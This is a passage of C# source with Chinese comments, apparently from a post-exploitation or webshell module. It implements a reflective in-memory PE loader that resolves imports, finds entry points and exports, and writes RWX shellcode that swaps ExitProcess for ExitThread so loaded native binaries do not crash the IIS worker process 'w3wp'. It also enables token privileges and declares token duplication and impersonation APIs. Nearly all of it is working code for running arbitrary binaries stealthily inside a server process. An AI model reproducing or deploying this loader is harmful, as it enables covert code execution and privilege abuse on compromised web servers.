                if ((is64 && token < 0) || (!is64 && (token & 0x80000000L) != 0))
                {
                    fn = GetProcAddressOrdinal(hModule, new IntPtr((int)(token & 0xFFFF)));
                }
                else
                {
                    int byName = (int)(token & 0x7FFFFFFF);
                    string name = Marshal.PtrToStringAnsi(Add(baseAddr, byName + 2));
                    fn = GetProcAddress(hModule, name);
                    if (fn != IntPtr.Zero && "ExitProcess".Equals(name))
                    {
                        // CRT 的 exit()/abort() 会把整个 w3wp 干掉; 换成只结束当前线程的桩。
                        fn = ExitThreadStub();
                    }
                }
                if (fn == IntPtr.Zero)
                {
                    return false;
                }
                IntPtr slot = Add(baseAddr, iatRva + idx * step);
                if (is64)
                {
                    Marshal.WriteInt64(slot, fn.ToInt64());
                }
                else
                {
                    Marshal.WriteInt32(slot, fn.ToInt32());
                }
                idx++;
            }
        }

        /** 生成 ExitThread(0xDEAD) 的小桩, 用来替换被导入的 ExitProcess。 */
        private static IntPtr exitThreadStub = IntPtr.Zero;

        private static IntPtr ExitThreadStub()
        {
            if (exitThreadStub != IntPtr.Zero)
            {
                return exitThreadStub;
            }
            IntPtr hKernel = LoadLibraryA("kernel32.dll");
            IntPtr pExitThread = GetProcAddress(hKernel, "ExitThread");
            if (pExitThread == IntPtr.Zero)
            {
                return IntPtr.Zero;
            }
            IntPtr mem = VirtualAlloc(IntPtr.Zero, new UIntPtr(32), MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
            if (mem == IntPtr.Zero)
            {
                return pExitThread;
            }
            int off;
            Marshal.WriteByte(mem, 0, 0xB9);          // mov ecx, 0xDEAD
            Marshal.WriteInt32(mem, 1, 0xDEAD);
            if (IntPtr.Size == 8)
            {
                Marshal.WriteByte(mem, 5, 0x48);      // mov rax, imm64
                Marshal.WriteByte(mem, 6, 0xB8);
                Marshal.WriteInt64(mem, 7, pExitThread.ToInt64());
                Marshal.WriteByte(mem, 15, 0xFF);     // jmp rax
                Marshal.WriteByte(mem, 16, 0xE0);
                off = 17;
            }
            else
            {
                Marshal.WriteByte(mem, 5, 0xB8);      // mov eax, imm32
                Marshal.WriteInt32(mem, 6, pExitThread.ToInt32());
                Marshal.WriteByte(mem, 10, 0xFF);     // jmp eax
                Marshal.WriteByte(mem, 11, 0xE0);
                off = 12;
            }
            FlushInstructionCache(GetCurrentProcess(), mem, new UIntPtr((uint)off));
            exitThreadStub = mem;
            return mem;
        }

        private static IntPtr EntryPoint(IntPtr baseAddr)
        {
            int nt = Marshal.ReadInt32(baseAddr, 0x3C);
            int opt = nt + 24;
            int entryRva = Marshal.ReadInt32(baseAddr, opt + 16);
            if (entryRva == 0)
            {
                return IntPtr.Zero;
            }
            return Add(baseAddr, entryRva);
        }

        private static IntPtr FindExport(IntPtr baseAddr, string wanted)
        {
            try
            {
                int nt = Marshal.ReadInt32(baseAddr, 0x3C);
                int opt = nt + 24;
                int magic = Marshal.ReadInt16(baseAddr, opt);
                int dataDir = opt + (magic == 0x20B ? 112 : 96);
                int expRva = Marshal.ReadInt32(baseAddr, dataDir);
                if (expRva == 0)
                {
                    return IntPtr.Zero;
                }
                long exp = baseAddr.ToInt64() + expRva;
                int nNames = Marshal.ReadInt32(new IntPtr(exp), 24);
                int aFuncs = Marshal.ReadInt32(new IntPtr(exp), 28);
                int aNames = Marshal.ReadInt32(new IntPtr(exp), 32);
                int aOrds = Marshal.ReadInt32(new IntPtr(exp), 36);
                int i;
                for (i = 0; i < nNames; i++)
                {
                    int nameRva = Marshal.ReadInt32(Add(baseAddr, aNames + i * 4));
                    string name = Marshal.PtrToStringAnsi(Add(baseAddr, nameRva));
                    if (name == wanted)
                    {
                        short ord = Marshal.ReadInt16(Add(baseAddr, aOrds + i * 2));
                        int funcRva = Marshal.ReadInt32(Add(baseAddr, aFuncs + ord * 4));
                        return Add(baseAddr, funcRva);
                    }
                }
            }
            catch (Exception)
            {
            }
            return IntPtr.Zero;
        }

        // ------------------------------------------------------------------
        // token privilege
        // ------------------------------------------------------------------

        private static bool EnablePrivilege(IntPtr token, string name, out int lastError)
        {
            lastError = 0;
            long luid;
            if (!LookupPrivilegeValueA(null, name, out luid))
            {
                lastError = Marshal.GetLastWin32Error();
                return false;
            }
            TOKEN_PRIVILEGES tp = new TOKEN_PRIVILEGES();
            tp.PrivilegeCount = 1;
            tp.Privilege.Luid = luid;
            tp.Privilege.Attributes = SE_PRIVILEGE_ENABLED;
            int cb = Marshal.SizeOf(typeof(TOKEN_PRIVILEGES));
            bool ok = AdjustTokenPrivileges(token, false, ref tp, cb, IntPtr.Zero, IntPtr.Zero);
            lastError = Marshal.GetLastWin32Error();
            // ERROR_NOT_ALL_ASSIGNED = 1300: 令牌里没有该特权
            return ok && lastError == 0;
        }

        // ------------------------------------------------------------------
        // native
        // ------------------------------------------------------------------

        private const uint MEM_COMMIT = 0x1000;
        private const uint MEM_RESERVE = 0x2000;
        private const uint MEM_RELEASE = 0x8000;
        private const uint PAGE_READONLY = 0x02;
        private const uint PAGE_READWRITE = 0x04;
        private const uint PAGE_EXECUTE_READ = 0x20;
        private const uint PAGE_EXECUTE_READWRITE = 0x40;
        private const uint TOKEN_ALL_ACCESS = 0xF01FF;
        private const uint SE_PRIVILEGE_ENABLED = 0x2;
        private const int SECURITY_IMPERSONATION = 2;
        private const int TOKEN_IMPERSONATION = 2;

        [StructLayout(LayoutKind.Sequential)]
        private struct LUID_AND_ATTRIBUTES
        {
            public long Luid;
            public uint Attributes;
        }

        [StructLayout(LayoutKind.Sequential)]
        private struct TOKEN_PRIVILEGES
        {
            public uint PrivilegeCount;
            public LUID_AND_ATTRIBUTES Privilege;
        }

        [UnmanagedFunctionPointer(CallingConvention.Cdecl)]
        private delegate IntPtr ExportFn(IntPtr commandLine);

        [UnmanagedFunctionPointer(CallingConvention.Winapi)]
        private delegate bool DllMainFn(IntPtr hinst, uint reason, IntPtr reserved);

        [DllImport("kernel32.dll", SetLastError = true)]
        private static extern IntPtr VirtualAlloc(IntPtr lpAddress, UIntPtr dwSize, uint flAllocationType, uint flProtect);

        [DllImport("kernel32.dll", SetLastError = true)]
        private static extern bool VirtualFree(IntPtr lpAddress, UIntPtr dwSize, uint dwFreeType);

        [DllImport("kernel32.dll", SetLastError = true)]
        private static extern bool VirtualProtect(IntPtr lpAddress, UIntPtr dwSize, uint flNewProtect, out uint lpflOldProtect);

        [DllImport("kernel32.dll", CharSet = CharSet.Ansi, SetLastError = true)]
        private static extern IntPtr LoadLibraryA(string lpFileName);

        [DllImport("kernel32.dll", CharSet = CharSet.Ansi, SetLastError = true)]
        private static extern IntPtr GetProcAddress(IntPtr hModule, string lpProcName);

        [DllImport("kernel32.dll", EntryPoint = "GetProcAddress", SetLastError = true)]
        private static extern IntPtr GetProcAddressOrdinal(IntPtr hModule, IntPtr ordinal);

        [DllImport("kernel32.dll")]
        private static extern IntPtr GetCurrentThread();

        [DllImport("kernel32.dll")]
        private static extern IntPtr GetCurrentProcess();

        [DllImport("kernel32.dll")]
        private static extern bool CloseHandle(IntPtr hObject);

        [DllImport("kernel32.dll", SetLastError = true)]
        private static extern IntPtr OpenProcess(uint access, bool inherit, int pid);

        [DllImport("kernel32.dll", SetLastError = true)]
        private static extern bool FlushInstructionCache(IntPtr hProcess, IntPtr lpBaseAddress, UIntPtr dwSize);

        [DllImport("kernel32.dll", SetLastError = true)]
        private static extern bool OpenThreadToken(IntPtr threadHandle, uint desiredAccess, bool openAsSelf, out IntPtr tokenHandle);

        [DllImport("kernel32.dll", SetLastError = true)]
        private static extern bool SetThreadToken(IntPtr threadHandle, IntPtr tokenHandle);

        [DllImport("kernel32.dll")]
        private static extern IntPtr LocalFree(IntPtr hMem);

        [DllImport("kernel32.dll", SetLastError = true)]
        private static extern IntPtr LocalSize(IntPtr hMem);

        [DllImport("kernel32.dll", SetLastError = true)]
        private static extern bool RtlAddFunctionTable(IntPtr functionTable, uint numberOfEntries, IntPtr baseAddress);

        [DllImport("advapi32.dll", SetLastError = true)]
        private static extern bool DuplicateTokenEx(IntPtr hExistingToken, uint dwDesiredAccess, IntPtr lpTokenAttributes,
                int impersonationLevel, int tokenType, out IntPtr phNewToken);

        [DllImport("advapi32.dll", CharSet = CharSet.Ansi, SetLastError = true)]
        private static extern bool LookupPrivilegeValueA(string systemName, string name, out long luid);

        [DllImport("advapi32.dll", SetLastError = true)]
        private static extern bool AdjustTokenPrivileges(IntPtr tokenHandle, bool disableAllPrivileges, ref TOKEN_PRIVILEGES newState, int bufferLength, IntPtr previousState, IntPtr returnLength);

        // ------------------------------------------------------------------
        // byte[] readers
        // ------------------------------------------------------------------

        /** 读 UTF-16LE 字符串, 最多 maxChars 个字符, 遇 NUL 截止 —— 不依赖缓冲区一定以 NUL 结尾。 */
        private static string ReadUnicodeZ(IntPtr p, int maxChars)
        {
            if (p == IntPtr.Zero)
            {
                return "";
            }
            StringBuilder sb = new StringBuilder();
            int i;
            for (i = 0; i < maxChars; i++)
            {
                short ch = Marshal.ReadInt16(p, i * 2);
                if (ch == 0)
                {
                    break;
                }
                sb.Append((char)(ushort)ch);
            }
            return sb.ToString();
        }

        private static int R16(byte[] d, int off)
        {
            return BitConverter.ToUInt16(d, off);
        }

        private static int R32(byte[] d, int off)
        {
            return BitConverter.ToInt32(d, off);
        }

        private static uint RU32(byte[] d, int off)
        {
            return BitConverter.ToUInt32(d, off);
        }

        private static long R64(byte[] d, int off)
        {
            return BitConverter.ToInt64(d, off);
        }
    }
}
